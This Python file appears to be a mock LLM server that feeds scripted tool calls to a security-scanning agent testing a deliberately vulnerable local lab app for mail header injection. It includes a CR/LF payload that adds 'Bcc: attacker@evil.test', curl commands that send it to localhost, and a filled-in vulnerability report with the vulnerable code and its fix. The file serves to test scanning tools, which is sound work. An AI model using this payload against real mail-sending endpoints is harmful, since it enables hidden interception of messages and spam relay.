#!/usr/bin/env python3
"""Strix-format mock LLM server, variant: mail header injection (GET
/contact?to=...&subject=...&body=... builds a raw outgoing-message string
by naive concatenation, so a CR/LF in `to` lets a caller inject an extra
header line such as Bcc) instead of SQLi/deserialize/mass_assignment/
ssrf/account_enum/xss/traversal/cmdi/header_injection, reusing the same
5-step script shape as mock_llm_server_deserialize.py (build payload ->
send -> verify -> report -> finish).
"""
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/mock_llm_mail_header_injection/requests.jsonl"
state = {"n": 0}

VULN_APP_PORT = os.environ.get("VULN_APP_PORT", "5100")
TO_PAYLOAD = "victim@example.com\nBcc: attacker@evil.test"
SUBJECT = "Hello"
BODY = "This is a test message."

BUILD_PAYLOAD_CMD = (
    f"printf 'payload=%s' '{TO_PAYLOAD}' > /tmp/mail_header_injection_payload.txt && echo payload written"
)
SEND_PAYLOAD_CMD = (
    f"curl -s -G http://127.0.0.1:{VULN_APP_PORT}/contact "
    f"--data-urlencode to='{TO_PAYLOAD}' --data-urlencode subject='{SUBJECT}' --data-urlencode body='{BODY}'"
)
VERIFY_CMD = (
    f"curl -s -G http://127.0.0.1:{VULN_APP_PORT}/contact "
    f"--data-urlencode to='{TO_PAYLOAD}' --data-urlencode subject='{SUBJECT}' --data-urlencode body='{BODY}' "
    "| grep -o 'Bcc: attacker@evil.test'"
)

REPORT_ARGS = {
    "title": "Mail Header Injection in /contact via unsanitized to parameter",
    "description": (
        "The `/contact` endpoint builds the raw outgoing-message text it "
        "would hand to an SMTP client by directly interpolating the "
        "caller-supplied `to` and `subject` parameters into a header "
        "block, with no validation that they are free of CR/LF "
        "characters. A `to` value containing a newline followed by a "
        "new header line (e.g. `Bcc: attacker@evil.test`) is accepted as "
        "a genuine additional header rather than as literal text in the "
        "recipient field."
    ),
    "target": "sqli-lab demo application, /contact endpoint",
    "endpoint": "/contact",
    "method": "GET",
    "impact": (
        "An attacker who can reach this endpoint can inject arbitrary "
        "mail headers -- most notably a `Bcc`, letting them silently "
        "receive a hidden copy of any message the application sends -- "
        "or other headers (`Cc`, a forged `From`) depending on what a "
        "real mail-sending integration built on this same pattern "
        "forwards to its SMTP client. This is the classic mail-header-"
        "injection primitive used for spam relay and covert message "
        "interception."
    ),
    "technical_analysis": (
        "The handler builds "
        "`raw_message = f\"To: {to_addr}\\nSubject: {subject}\\n\\n{body}\"` "
        "with plain string interpolation and no escaping. Because `\\n` "
        "in `to_addr` is not rejected, a value of "
        "`victim@example.com\\nBcc: attacker@evil.test` produces a `To:` "
        "line followed by a syntactically independent `Bcc:` header line "
        "in the constructed message text -- exactly the header-splitting "
        "primitive a real mail library's header validation exists to "
        "block."
    ),
    "poc_description": (
        "1. Request `/contact` with "
        "`to=victim@example.com\\nBcc: attacker@evil.test`.\n"
        "2. The returned raw message text contains a literal, independent "
        "`Bcc: attacker@evil.test` header line that the caller never "
        "legitimately set, confirming the newline was interpreted as a "
        "header separator rather than literal text.\n"
        "3. Re-request and grep specifically for that injected `Bcc` "
        "line to confirm it is present verbatim and not an artifact of "
        "the first request."
    ),
    "poc_script_code": (
        f"curl -s -G http://127.0.0.1:{VULN_APP_PORT}/contact "
        f"--data-urlencode to='{TO_PAYLOAD}' --data-urlencode subject='{SUBJECT}' --data-urlencode body='{BODY}'\n"
        "# -> To: victim@example.com\n"
        "# -> Bcc: attacker@evil.test   <- injected, not sent by the caller's intent\n"
        "# -> Subject: Hello\n"
        "# ->\n"
        "# -> This is a test message."
    ),
    "remediation_steps": (
        "Reject any header field (`to`, `subject`) containing CR or LF "
        "characters outright, rather than concatenating them into the "
        "message. The sibling `/contact_safe` handler in this same file "
        "already does this, matching the same guard Python's own "
        "`email.message.EmailMessage` enforces when used to build a "
        "real outgoing message."
    ),
    "evidence": (
        "The live response to the newline-plus-Bcc payload contained a "
        "literal, independent `Bcc: attacker@evil.test` header line that "
        "the application's own logic never emits under normal use, and a "
        "second, independent request reproduced the identical injected "
        "header -- confirming the behavior is deterministic and "
        "genuinely caused by the unsanitized to parameter."
    ),
    "assumptions": "None required -- the mail header injection was reproduced directly against the running target.",
    "counterevidence": (
        "Checked the sibling /contact_safe endpoint with the identical "
        "payload: it returned 'Error: invalid character in header "
        "field.' (400) instead of a constructed message, confirming the "
        "CR/LF rejection guard blocks the injection and the vulnerable "
        "behavior is specific to /contact."
    ),
    "confidence": "high",
    "severity_change_conditions": (
        "Would be higher if this endpoint were wired to a real SMTP "
        "client rather than returning the message text for inspection; "
        "this lab deliberately sends no real email, so the confirmed "
        "impact is limited to the demonstrated header-injection "
        "primitive itself rather than an observed spam-relay or BCC "
        "exfiltration in the wild."
    ),
    "fix_effort": "low",
    "cvss_breakdown": {
        "attack_vector": "N", "attack_complexity": "L", "privileges_required": "N",
        "user_interaction": "N", "scope": "U",
        "confidentiality": "L", "integrity": "L", "availability": "N",
    },
    "cwe": "CWE-93",
    "code_locations": [
        {
            "path": "security-scan/sqli-lab/vulnerable_app.py",
            "start_line": 739, "end_line": 749,
            "label": "contact handler builds raw_message from unsanitized to/subject",
            "fix_before": (
                "    to_addr = request.args.get(\"to\", \"\")\n"
                "    subject = request.args.get(\"subject\", \"\")\n"
                "    body = request.args.get(\"body\", \"\")\n"
                "    raw_message = f\"To: {to_addr}\\nSubject: {subject}\\n\\n{body}\"\n"
                "    return raw_message, 200"
            ),
            "fix_after": (
                "    to_addr = request.args.get(\"to\", \"\")\n"
                "    subject = request.args.get(\"subject\", \"\")\n"
                "    body = request.args.get(\"body\", \"\")\n"
                "    if \"\\r\" in to_addr or \"\\n\" in to_addr or \"\\r\" in subject or \"\\n\" in subject:\n"
                "        return \"Error: invalid character in header field.\", 400\n"
                "    raw_message = f\"To: {to_addr}\\nSubject: {subject}\\n\\n{body}\"\n"
                "    return raw_message, 200"
            ),
        },
    ],
}

FINISH_ARGS = {
    "executive_summary": (
        "One finding was confirmed and filed: mail header injection in "
        "/contact via the unsanitized to parameter, reproduced live by "
        "injecting an unauthorized Bcc header into the constructed "
        "message text and confirming it on a repeat request. Scripted "
        "mock run reusing the deserialize scenario's 5-step shape (build "
        "payload -> send -> verify -> report -> finish)."
    ),
    "methodology": (
        "Scripted mock LLM: sent a newline-plus-Bcc payload as the to "
        "parameter to /contact, observed the injected Bcc header line "
        "appear in the raw message text, re-verified by grepping a "
        "second response for that exact header line, filed the finding "
        "via create_vulnerability_report, then ended the scan."
    ),
    "technical_analysis": "See the filed vulnerability report for details.",
    "recommendations": "See the filed vulnerability report's remediation steps.",
}


def sse_chunk(w, obj):
    data = ("data: " + json.dumps(obj) + "\n\n").encode()
    w.write(("%x\r\n" % len(data)).encode() + data + b"\r\n")
    w.flush()


def sse_raw(w, raw_bytes):
    w.write(("%x\r\n" % len(raw_bytes)).encode() + raw_bytes + b"\r\n")
    w.flush()


def sse_end(w):
    w.write(b"0\r\n\r\n")
    w.flush()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}

        with open(LOG_PATH, "a") as f:
            f.write(json.dumps(req, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        tools = req.get("tools", [])
        sys.stderr.write(f"\n=== turn {n}: {len(tools)} tools, stream={req.get('stream')} ===\n")

        if not req.get("stream"):
            resp = {
                "id": f"chatcmpl-mock-{n}", "object": "chat.completion", "created": 0,
                "model": req.get("model", "mock-model"),
                "choices": [{"index": 0, "message": {"role": "assistant", "content": "OK"}, "finish_reason": "stop"}],
                "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        base = {"id": f"chatcmpl-mock-{n}", "object": "chat.completion.chunk", "created": 0,
                "model": req.get("model", "mock-model")}

        if not tools:
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {"role": "assistant", "content": "OK"}, "finish_reason": None}]})
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]})
        else:
            real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line).get("tools"))
            if real_turns_seen == 1:
                name, args = "exec_command", {"cmd": BUILD_PAYLOAD_CMD}
            elif real_turns_seen == 2:
                name, args = "exec_command", {"cmd": SEND_PAYLOAD_CMD}
            elif real_turns_seen == 3:
                name, args = "exec_command", {"cmd": VERIFY_CMD}
            elif real_turns_seen == 4:
                name, args = "create_vulnerability_report", REPORT_ARGS
            else:
                name, args = "finish_scan", FINISH_ARGS
            sys.stderr.write(f"    -> scripted call ({real_turns_seen}): {name}\n")

            call_id = f"call_mock_{n}"
            sse_chunk(self.wfile, {**base, "choices": [{
                "index": 0,
                "delta": {"role": "assistant", "tool_calls": [{
                    "index": 0, "id": call_id, "type": "function",
                    "function": {"name": name, "arguments": ""},
                }]},
                "finish_reason": None,
            }]})
            sse_chunk(self.wfile, {**base, "choices": [{
                "index": 0,
                "delta": {"tool_calls": [{"index": 0, "function": {"arguments": json.dumps(args)}}]},
                "finish_reason": None,
            }]})
            sse_chunk(self.wfile, {**base, "choices": [{"index": 0, "delta": {}, "finish_reason": "tool_calls"}]})

        sse_raw(self.wfile, b"data: [DONE]\n\n")
        sse_end(self.wfile)


if __name__ == "__main__":
    os.makedirs("/tmp/mock_llm_mail_header_injection", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8899
    srv = ThreadingHTTPServer(("127.0.0.1", port), Handler)
    sys.stderr.write(f"mock LLM server (mail_header_injection scenario) listening on 127.0.0.1:{port}\n")
    srv.serve_forever()
